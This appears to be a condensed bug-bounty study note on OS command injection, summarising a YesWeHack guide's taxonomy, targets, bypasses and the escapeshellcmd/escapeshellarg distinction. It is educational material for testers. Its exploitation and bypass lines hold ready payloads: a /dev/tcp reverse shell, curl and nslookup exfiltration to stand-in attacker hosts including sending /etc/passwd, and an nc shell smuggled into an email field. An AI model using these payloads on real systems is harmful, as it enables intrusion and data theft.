# Extracted: YesWeHack ultimate guide to OS command injection
Source: 02-yeswehack-os-command-injection.md | https://www.yeswehack.com/learn-bug-bounty/ultimate-guide-os-command-injection

- Vuln type / sub-variant: full taxonomy - classic/direct, blind, OOB, time-based, second-order; CWE-77 (command) vs CWE-88 (argument) injection.
- Target type: router dashboards (ping/dig), image converters (ImageMagick/ffmpeg), archive/tar, mail, any shell_exec/os.popen/system sink; registration email (second-order).
- Recon signal: functions suggesting shell exec; input reflected as command output or error.
- Root cause: unsanitized input concatenated into a system command, OR passed as an argument to a binary with a dangerous flag.
- Exploitation steps: classic `127.0.0.1' && ls -an / # -`; blind reverse shell `sh -i >& /dev/tcp/ip/port 0>&1`; OOB `curl "$(uname).attacker.com:9999"` / DNS `nslookup "\`id|xxd -p\`.evil.com"` / HTTP `curl http://evil/ -X POST -d "$(cat /etc/passwd)"`; time `sleep 7`/`ping -c 10 0`; second-order `attacker+$({nc,-c,sh,ip,port})@example.com`.
- Bypasses: breakout patterns `'; cmd # -` / `"; cmd; "` / `$(cmd)` / backticks / `||cmd||` / `&cmd # -`; no-space via `{nc,-c,sh}` / `${IFS}`.
- Impact: RCE with app privileges -> lateral movement. Real: CVE-2019-25224 WP DB Backup unauth RCE 70k installs.
- Bounty: n/a (reference).
- Lesson: KEY distinction - escapeshellcmd stops command injection but allows ARGUMENT injection; escapeshellarg stops both. OOB beats time-based when the command runs in a background/async context (you can't tell WHERE it executes). Second-order: plant a payload in a stored field (email), trigger via a later feature.
